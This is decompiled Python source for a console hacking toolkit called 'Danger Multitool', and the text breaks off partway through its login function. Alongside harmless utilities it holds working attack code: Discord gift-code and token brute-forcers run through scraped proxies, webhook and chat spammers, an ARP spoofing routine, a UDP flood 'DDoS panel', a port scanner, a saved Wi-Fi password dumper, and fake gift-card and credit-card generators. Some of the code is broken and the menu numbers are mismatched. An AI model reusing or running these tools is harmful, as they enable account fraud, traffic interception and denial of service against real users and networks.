# Decompiled with PyLingual (https://pylingual.io)
# Internal filename: mainer.py
# Bytecode version: 3.9.0beta5 (3425)
# Source timestamp: 1970-01-01 00:00:00 UTC (0)

global is_logged_in
try:
    from os import system, name
    import time
    import random
    import string
    import ctypes
    from time import sleep
    import os
    import threading
    import os.path
    import shutil
    import pyautogui
    from pytube import YouTube
    import qrcode
    import requests
    from colorama import Fore
    from pynput.keyboard import Listener, KeyCode
    from pynput.mouse import Button, Controller
    import pyshorteners
    import secrets
    from colored import fg
    from lxml.html import fromstring
    import base64
    from itertools import cycle
    import concurrent.futures
    import socket
    import urllib.request
    import urllib.error
    import scapy.all as scapy
    import subprocess
    import webbrowser
    from scapy.all import ARP, Ether, srp
    import sys
except:
    pass
try:
    ctypes.windll.kernel32.SetConsoleTitleW('Danger Multitool 1.0')
    cmd = 'mode 162,25'
    s = fg('#2B9D48')
    f = fg('#207837')
    os.system(cmd)
    is_logged_in = False
    gentype = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789'

    def clear():
        if name == 'nt':
            _ = system('cls')
        else:
            _ = system('clear')
    clear()

    def nitroGen():

        def nitro():
            print('')
        while True:
            code = ''.join(random.choices(string.ascii_uppercase + string.digits + string.ascii_lowercase, k=16))
            url = f'https://discordapp.com/api/v6/entitlements/gift-codes/{code}?with_application=false&with_subscription_plan=true'
            s = requests.session()
            response = s.get(url)
            nitro = f'{Fore.RED}https://discord.gift/{Fore.RED}' + code
            print('')
            if 'subscription_plan' in response.text:
                print(f'{Fore.GREEN}[+] {nitro}')
                print('FOUND CODE')
                with open('found.txt', 'w') as f:
                    f.write(nitro)
                    break
            else:
                print(f'{Fore.RED}[-] {nitro}')
                continue

    def phoneGen():
        clear()
        amount = int(input('How many [>>>]   '))
        for i in range(amount):
            phone = fake.phone_number()
            print(phone)
            print('')
            with open('Data/Phone_Numbers.txt', 'a') as f:
                f.write(phone)
        print('Done, Saved to Data/Phone_Numbers.txt')
        input()
        clear()
        MAIN_MENU()

    def youtubeDownload():
        clear()
        link = input('Enter Youtube Link [>>>]  ')
        PATH = input('Enter file path [>>>]  ')
        print('')
        yt = YouTube(link)
        ys = yt.streams.get_highest_resolution()
        ys.download(output_path=PATH)
        print('Download Complete!')
        input()
        clear()
        MAIN_MENU()

    def chatSpammer():
        clear()
        word_choice = input('Enter word to spam [>>>]  ')
        word_times = int(input('How many times [>>>]  '))
        sleep(0.5)
        clear()
        print('Starting in 5 seconds')
        sleep(5)
        for i in range(word_times):
            pyautogui.write(word_choice)
            sleep(0.5)
            pyautogui.press('enter')
        print('Done spamming!')
        sleep(3)
        input()
        clear()
        MAIN_MENU()

    def autoClicker():
        clear()
        print("Press 'O' to start and press 'L' to stop")
        sleep(0.5)
        delay = 0.01
        button = Button.right
        start_stop_key = KeyCode(char='o')
        stop_key = KeyCode(char='l')

        class ClickMouse(threading.Thread):

            def __init__(self, delay, button):
                super(ClickMouse, self).__init__()
                self.delay = delay
                self.button = button
                self.running = False
                self.program_running = True

            def start_clicking(self):
                self.running = True

            def stop_clicking(self):
                self.running = False

            def exit(self):
                self.stop_clicking()
                self.program_running = False

            def run(self):
                while self.program_running:
                    while self.running:
                        mouse.click(self.button)
                        time.sleep(self.delay)
                    time.sleep(0.1)
        mouse = Controller()
        click_thread = ClickMouse(delay, button)
        click_thread.start()

        def on_press(key):
            if key == start_stop_key:
                if click_thread.running:
                    click_thread.stop_clicking()
                else:
                    click_thread.start_clicking()
            elif key == stop_key:
                click_thread.exit()
                listener.stop()
        with Listener(on_press=on_press) as listener:
            listener.join()

    def ipPinger():
        try:
            clear()
            inp = input('Enter ip to ping [>>>]  ')
            sleep(0.5)
            print('')
            os.system(f'ping {inp}')
            input()
            clear()
            MAIN_MENU()
        except:
            print('[-] Somthing went wrong')

    def ipTracer():
        try:
            ip_address = input('Enter ip [>>>]  ')
            response = requests.get(f'https://ipapi.co/{ip_address}/json/').json()
            location_data = {'ip': ip_address, 'city': response.get('city'), 'region': response.get('region'), 'country': response.get('country_name')}
            print(location_data)
            input()
            clear()
            MAIN_MENU()
        except:
            print('[-] Somthing went wrong')

    def VISbtcMiner():
        try:
            continuing = True
            btcval = 31025
            for i in range(100000000):
                if continuing == True:
                    sleep(0.01)
                    ranInt = random.randint(0, 2500)
                    if ranInt <= 1:
                        randomBTC = random.randint(1, 1000) / 100
                        if randomBTC % 1 == 2:
                            print(Fore.WHITE + '> ' + secrets.token_hex(random.randint(22, 22)) + Fore.GREEN + ' > ' + str(randomBTC) + ' BTC ($' + str('{:,}'.format(btcval * randomBTC)) + '0)')
                        else:
                            print(Fore.WHITE + '> 0x' + secrets.token_hex(random.randint(22, 22)) + Fore.GREEN + ' > ' + str(randomBTC) + ' BTC ($' + str('{:,}'.format(btcval * randomBTC)) + ')')
                            answer = input('> Would you like to continue y/n [>>>]  ').lower()
                        if answer == 'y':
                            continuing = True
                        else:
                            continuing = False
                    else:
                        print('[-]' + Fore.WHITE + ' ' + secrets.token_hex(random.randint(22, 22)) + Fore.RED + ' > 0.00 BTC ($0.00)')
                else:
                    input()
                    clear()
                    MAIN_MENU()
        except:
            print('[-] Somthing went wrong')

    def robloxCardGen():
        clear()
        n = int(input('How many Roblox Cards [>>>]  '))
        print('')
        gentype = '0123456789'
        for x in range(n):
            generate1 = random.choice(gentype)
            generate2 = random.choice(gentype)
            generate3 = random.choice(gentype)
            space1 = '-'
            generate4 = random.choice(gentype)
            generate5 = random.choice(gentype)
            generate6 = random.choice(gentype)
            space2 = '-'
            generate7 = random.choice(gentype)
            generate8 = random.choice(gentype)
            generate9 = random.choice(gentype)
            generate10 = random.choice(gentype)
            newline = '\n'
            with open('Data/Roblox_Gift_Card.txt', 'a') as f:
                f.write(generate1 + generate2 + generate3 + space1 + generate4 + generate5 + space1 + generate6 + space2 + generate7 + generate8 + generate9 + space2 + generate10 + newline)
            print(generate1 + generate2 + generate3 + space1 + generate4 + generate5 + space1 + generate6 + space2 + generate7 + generate8 + generate9 + space2 + generate10 + newline)
        print('')
        print('Done!, Saved to data folder')
        input()
        clear()
        MAIN_MENU()

    def amazonCardGen():
        clear()
        n = int(input('How many Amazon Gift Cards [>>>]  '))
        print('')
        for x in range(n):
            generate1 = random.choice(gentype)
            generate2 = random.choice(gentype)
            generate3 = random.choice(gentype)
            generate4 = random.choice(gentype)
            space1 = '-'
            generate5 = random.choice(gentype)
            generate6 = random.choice(gentype)
            generate7 = random.choice(gentype)
            generate8 = random.choice(gentype)
            generate9 = random.choice(gentype)
            generate10 = random.choice(gentype)
            space2 = '-'
            generate11 = random.choice(gentype)
            generate12 = random.choice(gentype)
            generate13 = random.choice(gentype)
            generate14 = random.choice(gentype)
            newline = '\n'
            with open('Data/Amazon_Gift_Card.txt', 'a') as f:
                f.write(generate1 + generate2 + generate3 + generate4 + space1 + generate5 + generate6 + generate7 + generate8 + generate9 + generate10 + space2 + generate11 + generate12 + generate13 + generate14 + newline)
            print(generate1 + generate2 + generate3 + generate4 + space1 + generate5 + generate6 + generate7 + generate8 + generate9 + generate10 + space2 + generate11 + generate12 + generate13 + generate14 + newline)
        print('')
        print('Done!, Saved to data folder')
        input()
        clear()
        MAIN_MENU()

    def steamCardGen():
        clear()
        n = int(input('How many Steam Gift Cards [>>>]  '))
        print('')
        gentype = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789'
        for x in range(n):
            generate1 = random.choice(gentype)
            generate2 = random.choice(gentype)
            generate3 = random.choice(gentype)
            generate4 = random.choice(gentype)
            space1 = '-'
            generate5 = random.choice(gentype)
            generate6 = random.choice(gentype)
            generate7 = random.choice(gentype)
            generate8 = random.choice(gentype)
            generate9 = random.choice(gentype)
            generate10 = random.choice(gentype)
            space2 = '-'
            generate11 = random.choice(gentype)
            generate12 = random.choice(gentype)
            generate13 = random.choice(gentype)
            generate14 = random.choice(gentype)
            generate15 = random.choice(gentype)
            newline = '\n'
            with open('Data/Steam_Gift_Card.txt', 'a') as f:
                f.write(generate1 + generate2 + generate3 + generate4 + generate5 + space1 + generate6 + generate7 + generate8 + generate9 + generate10 + space2 + generate11 + generate12 + generate13 + generate14 + generate15 + newline)
            print(generate1 + generate2 + generate3 + generate4 + generate5 + space1 + generate6 + generate7 + generate8 + generate9 + generate10 + space2 + generate11 + generate12 + generate13 + generate14 + generate15 + newline)
        print('')
        print('Done!, Saved to data folder')
        input()
        clear()
        MAIN_MENU()

    def netflixCardGen():
        clear()
        n = int(input('How many Netflix Gift Cards [>>>]  '))
        print('')
        for x in range(n):
            generate1 = random.choice(gentype)
            generate2 = random.choice(gentype)
            generate3 = random.choice(gentype)
            generate4 = random.choice(gentype)
            space1 = '-'
            generate5 = random.choice(gentype)
            generate6 = random.choice(gentype)
            generate7 = random.choice(gentype)
            generate8 = random.choice(gentype)
            generate9 = random.choice(gentype)
            generate10 = random.choice(gentype)
            space2 = '-'
            generate11 = random.choice(gentype)
            generate12 = random.choice(gentype)
            generate13 = random.choice(gentype)
            generate14 = random.choice(gentype)
            newline = '\n'
            with open('Data/Netflix_Gift_Card.txt', 'a') as f:
                f.write(generate1 + generate2 + generate3 + generate4 + space1 + generate5 + generate6 + generate7 + generate8 + generate9 + generate10 + space2 + generate11 + generate12 + generate13 + generate14 + newline)
            print(generate1 + generate2 + generate3 + generate4 + space1 + generate5 + generate6 + generate7 + generate8 + generate9 + generate10 + space2 + generate11 + generate12 + generate13 + generate14 + newline)
        print('')
        print('Done!, Saved to data folder')
        input()
        clear()
        MAIN_MENU()

    def fortniteCardGen():
        clear()
        n = int(input('How many Fortnite Gift Cards [>>>]  '))
        print('')
        for x in range(n):
            generate1 = random.choice(gentype)
            generate2 = random.choice(gentype)
            generate3 = random.choice(gentype)
            generate4 = random.choice(gentype)
            generate5 = random.choice(gentype)
            space1 = '-'
            generate6 = random.choice(gentype)
            generate7 = random.choice(gentype)
            generate8 = random.choice(gentype)
            generate9 = random.choice(gentype)
            space2 = '-'
            generate10 = random.choice(gentype)
            generate11 = random.choice(gentype)
            generate12 = random.choice(gentype)
            generate13 = random.choice(gentype)
            newline = '\n'
            with open('Data/Fortnite_Gift_Card.txt', 'a') as f:
                f.write(generate1 + generate2 + generate3 + generate4 + generate5 + space1 + generate6 + generate7 + generate8 + generate9 + space2 + generate10 + generate11 + generate12 + generate13 + newline)
            print(generate1 + generate2 + generate3 + generate4 + generate5 + space1 + generate6 + generate7 + generate8 + generate9 + space2 + generate10 + generate11 + generate12 + generate13 + newline)
        print('')
        print('Done!, Saved to data folder')
        input()
        clear()
        MAIN_MENU()

    def xboxCardGen():
        clear()
        n = int(input('How many XBOX Gift Cards [>>>]  '))
        print('')
        gentype = 'ABCDEFGHJHIKLMNOPQRSTUVWXYZ0123456789'
        for x in range(n):
            generate1 = random.choice(gentype)
            generate2 = random.choice(gentype)
            generate3 = random.choice(gentype)
            generate4 = random.choice(gentype)
            generate5 = random.choice(gentype)
            space1 = '-'
            generate6 = random.choice(gentype)
            generate7 = random.choice(gentype)
            generate8 = random.choice(gentype)
            generate9 = random.choice(gentype)
            generate10 = random.choice(gentype)
            space2 = '-'
            generate11 = random.choice(gentype)
            generate12 = random.choice(gentype)
            generate13 = random.choice(gentype)
            generate14 = random.choice(gentype)
            generate15 = random.choice(gentype)
            space3 = '-'
            generate16 = random.choice(gentype)
            generate17 = random.choice(gentype)
            generate18 = random.choice(gentype)
            generate19 = random.choice(gentype)
            generate20 = random.choice(gentype)
            space4 = '-'
            generate21 = random.choice(gentype)
            generate22 = random.choice(gentype)
            generate23 = random.choice(gentype)
            generate24 = random.choice(gentype)
            generate25 = random.choice(gentype)
            newline = '\n'
            with open('Data/Fortnite_Gift_Card.txt', 'a') as f:
                f.write(generate1 + generate2 + generate3 + generate4 + generate5 + space1 + generate6 + generate7 + generate8 + generate9 + generate10 + space2 + generate11 + generate12 + generate13 + generate14 + generate15 + space3 + generate16 + generate17 + generate18 + generate19 + generate20 + space4 + generate21 + generate22 + generate23 + generate24 + generate25 + newline)
            print(generate1 + generate2 + generate3 + generate4 + generate5 + space1 + generate6 + generate7 + generate8 + generate9 + generate10 + space2 + generate11 + generate12 + generate13 + generate14 + generate15 + space3 + generate16 + generate17 + generate18 + generate19 + generate20 + space4 + generate21 + generate22 + generate23 + generate24 + generate25 + newline)
        print('')
        print('Done!, Saved to data folder')
        input()
        clear()
        MAIN_MENU()

    def visualethMiner():
        clear()
        amount = int(input('How many [>>>]   '))
        length = 20
        length = length - 1
        lower = string.ascii_lowercase
        num = '0123456789'
        full_list = '0x'
        for i in range(amount):
            for i in range(length):
                x = random.choice(lower)
                i = random.choice(num)
                full_list += x
                full_list += i
            print('[+] ' + full_list)
            with open('Data/Fortnite_Gift_Card.txt', 'a') as f:
                f.write(full_list)
            print('')
        print('Done, Saved to data folder as ')
        input()
        clear()
        MAIN_MENU()

    def proxyChecker():
        clear()
        enter_proxy = input('Enter proxy to check [>>>]   ')

        def is_bad_proxy(pip):
            try:
                proxy_handler = urllib.request.ProxyHandler({'http': pip})
                opener = urllib.request.build_opener(proxy_handler)
                opener.addheaders = [('User-agent', 'Mozilla/5.0')]
                urllib.request.install_opener(opener)
                req = urllib.request.Request('http://www.example.com')
                sock = urllib.request.urlopen(req)
            except urllib.error.HTTPError as e:
                print('Error code: ', e.code)
                return e.code
            except Exception as detail:
                print('ERROR:', detail)
                return True
            return False

        def main(pro):
            socket.setdefaulttimeout(120)
            proxyList = [pro]
            for currentProxy in proxyList:
                if is_bad_proxy(currentProxy):
                    print('Bad Proxy %s' % currentProxy)
                else:
                    print('%s is working' % currentProxy)
        if __name__ == '__main__':
            main(enter_proxy)
        print('')
        input()
        clear()
        MAIN_MENU()

    def proxyScraper():
        clear()
        url = 'https://sslproxies.org/'
        response = requests.get(url)
        parser = fromstring(response.text)
        proxies = set()
        for i in parser.xpath('//tbody/tr')[:10]:
            if i.xpath('.//td[7][contains(text(),"yes")]'):
                proxy = ':'.join([i.xpath('.//td[1]/text()')[0], i.xpath('.//td[2]/text()')[0]])
                proxies.add(proxy)
        print(proxies)
        print('')
        print('Done!')
        input()
        clear()
        MAIN_MENU()

    def qrCodeGen():
        try:
            clear()
            input_data = input('Enter link [>>>]  ')
            print('')
            input_format = input('Filename [>>>]  ')
            qr = qrcode.QRCode(version=1, box_size=10, border=5)
            qr.add_data(input_data)
            qr.make(fit=True)
            img = qr.make_image(fill='black', back_color='white')
            img.save(f'{input_format}.png')
            print('')
            print(f'Done, Saved to Data/{input_format}.png')
        except:
            print('[-] Somthing went wrong')

    def passwordGen():
        try:
            clear()
            characters = list(string.ascii_letters + string.digits + '!@#$%^&*()')
            length = int(input('Password length [>>>]   '))
            random.shuffle(characters)
            password = []
            for i in range(length):
                password.append(random.choice(characters))
            random.shuffle(password)
            print(''.join(password))
            input()
            clear()
            MAIN_MENU()
        except:
            print('[-] Somthing went wrong')

    def randomIpGen():
        try:
            print(fake.ipv4_private())
            input()
            clear()
            MAIN_MENU()
        except:
            print('[-] Somthing went wrong')

    def get_proxies():
        url = 'https://sslproxies.org/'
        response = requests.get(url)
        parser = fromstring(response.text)
        proxies = set()
        for i in parser.xpath('//tbody/tr')[:10]:
            if i.xpath('.//td[7][contains(text(),"yes")]'):
                proxy = ':'.join([i.xpath('.//td[1]/text()')[0], i.xpath('.//td[2]/text()')[0]])
                proxies.add(proxy)
        return proxies

    def tokenGen():
        clear()
        N = int(input('Generate amount [>>>]   '))
        count = 0
        current_path = os.path.dirname(os.path.realpath(__file__))
        url = 'https://discordapp.com/api/v6/users/@me/library'
        while int(count) < int(N):
            tokens = []
            base64_string = '=='
            while base64_string.find('==') != -1:
                sample_string = str(random.randint(0, 999999999999999999))
                sample_string_bytes = sample_string.encode('ascii')
                base64_bytes = base64.b64encode(sample_string_bytes)
                base64_string = base64_bytes.decode('ascii')
            token = base64_string + '.' + random.choice(string.ascii_letters).upper() + ''.join((random.choice(string.ascii_letters + string.digits) for _ in range(5))) + '.' + ''.join((random.choice(string.ascii_letters + string.digits) for _ in range(27)))
            count += 1
            tokens.append(token)
            proxies = get_proxies()
            proxy_pool = cycle(proxies)
            for token in tokens:
                proxy = next(proxy_pool)
                header = {'Content-Type': 'application/json', 'authorization': token}
                r = requests.get(url, headers=header, proxies={'http': proxy})
                print(token)
                if r.status_code == 200:
                    print('\x1b[32;1m[+] Token Works!\x1b[0m')
                    f = open(current_path + '/' + 'workingtokens.txt', 'a')
                    f.write(token + '\n')
                elif 'rate limited.' in r.text:
                    print('[-] You are being rate limited.')
                else:
                    print('\x1b[31m[-] Invalid Token.\x1b[0m')
            tokens.remove(token)
        print('')
        print('Done!')
        input()
        clear()
        MAIN_MENU()

    def webhookSpammer():
        msg = input('WebHook Spam Message [>>>]  ')
        webhook = input('WebHook URL [>>>]  ')
        try:
            times = int(input('How many times [>>>]   '))
        except:
            print('Error, Make sure you type a number')

        def spam(msg, webhook):
            while True:
                try:
                    data = requests.post(webhook, json={'content': msg})
                    if data.status_code == 204:
                        print(f'Sent MSG {msg}')
                except:
                    print('Bad Webhook :' + webhook)
                    time.sleep(5)
                    exit()
        for i in range(times):
            spam(msg, webhook)
        print('Done')
        print('')
        input()
        clear()
        MAIN_MENU()

    def imageDownloader():
        clear()
        url = input('Image URL [>>>]  ')
        file_name = input('File name [>>>]   ')
        res = requests.get(url, stream=True)
        if res.status_code == 200:
            with open(file_name, 'wb') as f:
                shutil.copyfileobj(res.raw, f)
            print('Image sucessfully Downloaded: ', file_name)
            input()
            clear()
            MAIN_MENU()
        else:
            print("Image Couldn't be retrieved")

    def spotifyDownloader():
        clear()
        song_url = input('Url [>>>]  ')
        os.system(f'spotdl {song_url}')
        os.remove('.spotdl-cache')
        print('Saved to File Path')
        input()
        clear()
        MAIN_MENU()

    def urlShortner():
        clear()
        long_url = input('Enter URL to shorten [>>>]  ')
        type_tiny = pyshorteners.Shortener()
        short_url = type_tiny.tinyurl.short(long_url)
        print(f'[+] {short_url}')
        input()
        clear()
        MAIN_MENU()

    def ipAdressLookup():
        clear()
        place = input('Enter IP address [>>>]   ')
        response = requests.get(f'https://ipapi.co/{place}/json/').json()
        city = response.get('city')
        BASE_URL = f'https://www.google.se/maps/place/{city}'
        print(BASE_URL)
        input()
        clear()
        MAIN_MENU()

    def fakeInfoGen():
        try:
            clear()
            amount = int(input('How many personal information [>>>]  '))
            for i in range(amount):
                adrr = fake.address()
                name = fake.name()
                with open('Data/Personal_info.txt', 'a') as f:
                    f.write(name + ' ' + adrr)
                print('')
                print(name + ' ' + adrr)
            print('Done, Saved to Data folder as Personal_info.txt')
            input()
            clear()
            MAIN_MENU()
        except:
            print('[-] Somthing went wrong')

    def fakeCardGen():
        try:
            clear()
            amount = int(input('Generate Amount [>>>]   '))
            print('')
            get = fake.credit_card_full()
            for i in range(amount):
                with open('Data/Credit_Cards.txt', 'a') as f:
                    f.write(get)
                print('')
                print(get)
            print('Done, Saved to Data folder as Credit_Cards.txt')
            input()
            clear()
            MAIN_MENU()
        except:
            print('[-] Somthing went wrong')

    def g(rolls):
        data = 'qwertyuioplkjhgfdsazxcvbnm1234567890QWERTYUIOPLKJHGFDSAZXCVBNM'
        result = ''
        while rolls >= 1:
            c = random.choice(data)
            result = c + result
            rolls = rolls - 1
        return result

    def paypalCardGen():
        clear()
        amount = int(input('How many cards [>>>]   '))
        for x in range(amount):
            k = g(4) + '-' + g(4) + '-' + g(4)
            print('')
            print(k)
            with open('Data/Paypal_Cards.txt', 'a') as f:
                f.write(k)
        print('')
        print('Done, Saved to Data folder as Paypal_Cards.txt')
        input()
        clear()
        MAIN_MENU()

    def ebayCardGen():
        clear()
        amount = int(input('How many cards [>>>]   '))
        for x in range(amount):
            k = g(10)
            print('')
            print(k)
            with open('Data/Ebay_Cards.txt', 'a') as f:
                f.write(k)
        print('')
        print('Done, Saved to Data folder as Ebay_Cards.txt')
        input()
        clear()
        MAIN_MENU()

    def ipPuller():
        clear()
        urllib.urlopen('https://iplogger.org/')
        input()
        clear()
        MAIN_MENU()

    def nmapScanner():
        print_lock = threading.Lock()
        clear()

        def scan(ip, port):
            scanner = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            scanner.settimeout(100)
            try:
                scanner.connect((ip, port))
                scanner.close()
                with print_lock:
                    print(Fore.WHITE + f'[{port}]' + Fore.GREEN + ' Open')
            except:
                MAIN_MENU()

        def main():
            ip = input('Enter the IP to scan 127.0.0.1 Default [>>>]    ')
            print('[*] Checking from port 1 to port 65535')
            with concurrent.futures.ThreadPoolExecutor(max_workers=100) as executor:
                for port in range(65535):
                    executor.submit(scan, ip, port + 1)
        if __name__ == '__main__':
            main()
        print('')
        input()
        clear()
        MAIN_MENU()

    def Spoofer():

        def mac(ip):
            arp_request = scapy.ARP(pdst=ip)
            br = scapy.Ether(dst='ff:ff:ff:ff:ff:ff')
            arp_req_br = br / arp_request
            list_1 = scapy.srp(arp_req_br, timeout=5, verbose=False)[0]
            return list_1[0][1].hwsrc

        def spoof(targ, spoof):
            packet = scapy.ARP(op=2, pdst=targ, hwdst=mac(targ), psrc=spoof)
            scapy.send(packet, verbose=False)

        def reset(dest_ip, src_ip):
            dest_mac = mac(dest_ip)
            source_mac = mac(src_ip)
            packet = scapy.ARP(op=2, pdst=dest_ip, hwdst=dest_mac, psrc=src_ip, hwsrc=source_mac)
            scapy.send(packet, verbose=False)
        target_ip = input('[*] Enter Target IP [>>>]  ')
        gateway_ip = input('[*] Enter Gateway IP [>>>]  ')
        try:
            countpackets = 0
            while True:
                spoof(target_ip, gateway_ip)
                spoof(gateway_ip, target_ip)
                countpackets = countpackets + 2
                print('\r[*] Packets Sent ' + str(countpackets), end='')
                time.sleep(2)
        except KeyboardInterrupt:
            print('\nCtrl + C pressed............. Quitting. ')
            reset(gateway_ip, target_ip)
            reset(target_ip, gateway_ip)
            print('[*] Arp Spoof Stopped, IP restored. ')
        print('')
        print('Done')
        input()
        clear()
        MAIN_MENU()

    def ipPortPinger():
        clear()
        ip = input('Enter IP Address [>>>]  ')
        port = input('Enter port [>>>]  ')
        print('')
        os.system(f'ping {ip}:{port}')
        print('')
        print('Done')
        input('')
        clear()
        MAIN_MENU()

    def ipToHostConverter():
        adress = input('Enter Adress [>>>]   ')
        print('')
        print(socket.gethostbyaddr(adress))
        print('')
        input()
        clear()
        MAIN_MENU()

    def wifiPasswords():
        clear()
        meta_data = subprocess.check_output(['netsh', 'wlan', 'show', 'profiles'])
        data = meta_data.decode('utf-8', errors='backslashreplace')
        data = data.split('\n')
        profiles = []
        for i in data:
            if 'All User Profile' in i:
                i = i.split(':')
                i = i[1]
                i = i[1:-1]
                profiles.append(i)
        print('{:<30}| {:<}'.format('Wi-Fi Name', 'Password'))
        print('----------------------------------------------')
        for i in profiles:
            try:
                results = subprocess.check_output(['netsh', 'wlan', 'show', 'profile', i, 'key = clear'])
                results = results.decode('utf-8', errors='backslashreplace')
                results = results.split('\n')
                results = [b.split(':')[1][1:-1] for b in results if 'Key Content' in b]
                try:
                    print('{:<30}| {:<}'.format(i, results[0]))
                except IndexError:
                    print('{:<30}| {:<}'.format(i, ''))
            except subprocess.CalledProcessError:
                print('Encoding Error Occurred')
        print('')
        print('Done')
        input()
        clear()
        MAIN_MENU()

    def ddosPanel():
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        bytes = random._urandom(1490)
        ip = input('IP Target [>>>]   ')
        port = input('Port [>>>]  ')
        print('Starting...')
        print('[                    ] 0% ')
        sleep(1)
        print('[=====               ] 25%')
        sleep(1)
        print('[==========          ] 50%')
        sleep(1)
        print('[===============     ] 75%')
        sleep(1)
        print('[====================] 100%')
        sleep(2)
        sent = 0
        while True:
            sock.sendto(bytes, (ip, port))
            sent = sent + 1
            port = port + 1
            print('Sent %s packet to %s throught port:%s' % (sent, ip, port))
            if port == 65534:
                port = 1
                break
        print('')
        print('Done')
        input()
        clear()
        MAIN_MENU()

    def emailLookup():
        clear()
        inp = input('Enter url [>>>]   ')
        print('')
        os.system(f'emailfinder -d {inp}')
        print('')
        print('Done')
        input()
        clear()
        MAIN_MENU()

    def Person():
        clear()
        print(fake.profile())
        input()
        clear()
        MAIN_MENU()

    def wifi():
        clear()
        target_ip = '192.168.1.1/24'
        arp = ARP(pdst=target_ip)
        ether = Ether(dst='ff:ff:ff:ff:ff:ff')
        packet = ether / arp
        result = srp(packet, timeout=3, verbose=0)[0]
        clients = []
        for sent, received in result:
            clients.append({'ip': received.psrc, 'mac': received.hwsrc})
        print('Available devices in the network:')
        print('IP                  MAC')
        for client in clients:
            print('{:16}    {}'.format(client['ip'], client['mac']))
        print('')
        input()
        clear()
        MAIN_MENU()

    def MAIN_MENU():
        os.system('color a')
        if is_logged_in == True:
            clear()
            print(f'\n    {s}\t\t\t\t\t\t\t██████╗  █████╗ ███╗   ██╗ ██████╗ ███████╗██████╗ \n    {f}\t\t\t\t\t\t\t██╔══██╗██╔══██╗████╗  ██║██╔════╝ ██╔════╝██╔══██╗\n    {s}\t\t\t\t\t\t\t██║  ██║███████║██╔██╗ ██║██║  ███╗█████╗  ██████╔╝\n    {f}\t\t\t\t\t\t\t██║  ██║██╔══██║██║╚██╗██║██║   ██║██╔══╝  ██╔══██╗\n    {s}\t\t\t\t\t\t\t██████╔╝██║  ██║██║ ╚████║╚██████╔╝███████╗██║  ██║\n    {f}\t\t\t\t\t\t\t╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═══╝ ╚═════╝ ╚══════╝╚═╝  ╚═╝\n    {s}                                                                                                           \t\t           \t\t\t\t            \n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n[1] Nitro Generator\t\t [10] Amazon Card Gen\t\t [19] Password Generator\t [28] Fake Info Gen            [38] DDos Panel\n[2] Phonenumber Generator\t [11] Steam Card Gen\t\t [20] Random IP Generator\t [29] Fake Card Gen            [39] Fake Profile\n[3] Youtube Downloader  \t [12] Netflix Card Gen\t\t [21] Token Generator\t\t [30] Paypal Card Gen          [40] Wifi Scanner\n[4] Chat Spammer\t\t [13] Fortnite Card Gen\t         [22] Webhook Spammer\t\t [31] Ebay Card Gen             \n[5] Auto Clicker\t\t [14] Xbox Card Gen\t\t [23] IP Address Lookup\t\t [32] IP Puller                        \n[6] IP Pinger\t\t \t [15] Visual ETH Miner \t         [24] NMAP Scanner               [33] Spoofer\n[7] IP Tracer\t\t \t [16] Proxy Checker\t\t [25] Image Downloader           [34] IP Port Pinger\n[8] Visual BTC Miner         \t [17] Proxy Scraper\t\t [26] Spotify Downloader         [35] Ip To Host   \n[9] Roblox Card Gen         \t [18] QR Code Gen\t\t [27] URL Shorten                [36] Wifi Passwords\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n            ')
            answer = input('Option Here [>>>] ').lower()
            try:
                if answer == '1':
                    nitroGen()
                elif answer == '2':
                    phoneGen()
                elif answer == '3':
                    youtubeDownload()
                elif answer == '4':
                    chatSpammer()
                elif answer == '5':
                    autoClicker()
                elif answer == '6':
                    ipPinger()
                elif answer == '7':
                    ipTracer()
                elif answer == '8':
                    VISbtcMiner()
                elif answer == '9':
                    robloxCardGen()
                elif answer == '10':
                    amazonCardGen()
                elif answer == '11':
                    steamCardGen()
                elif answer == '12':
                    netflixCardGen()
                elif answer == '13':
                    fortniteCardGen()
                elif answer == '14':
                    xboxCardGen()
                elif answer == '15':
                    visualethMiner()
                elif answer == '16':
                    proxyChecker()
                elif answer == '17':
                    proxyScraper()
                elif answer == '18':
                    qrCodeGen()
                elif answer == '19':
                    passwordGen()
                elif answer == '20':
                    randomIpGen()
                elif answer == '21':
                    tokenGen()
                elif answer == '22':
                    webhookSpammer()
                elif answer == '23':
                    ipAdressLookup()
                elif answer == '24':
                    imageDownloader()
                elif answer == '25':
                    spotifyDownloader()
                elif answer == '26':
                    urlShortner()
                elif answer == '27':
                    fakeInfoGen()
                elif answer == '28':
                    fakeCardGen()
                elif answer == '29':
                    paypalCardGen()
                elif answer == '30':
                    ebayCardGen()
                elif answer == '31':
                    ipPuller()
                elif answer == '32':
                    nmapScanner()
                elif answer == '33':
                    Spoofer()
                elif answer == '34':
                    ipPortPinger()
                elif answer == '35':
                    ipToHostConverter()
                elif answer == '36':
                    wifiPasswords()
                elif answer == '37':
                    ddosPanel()
                elif answer == '38':
                    emailLookup()
                elif answer == '39':
                    Person()
                elif answer == '40':
                    wifi()
                if answer == 'm':
                    try:
                        d = os.getcwd()
                        str(d)
                        full = f'{d}\\Methodes'
                        path = full
                        webbrowser.open(path)
                        clear()
                        MAIN_MENU()
                    except FileNotFoundError:
                        print('Methodes folder not found, Please create one if not exsists in root folder')
            except:
                MAIN_MENU()

    def enter_password():
        global is_logged_in
        if is_logged_in == False:
            while True:
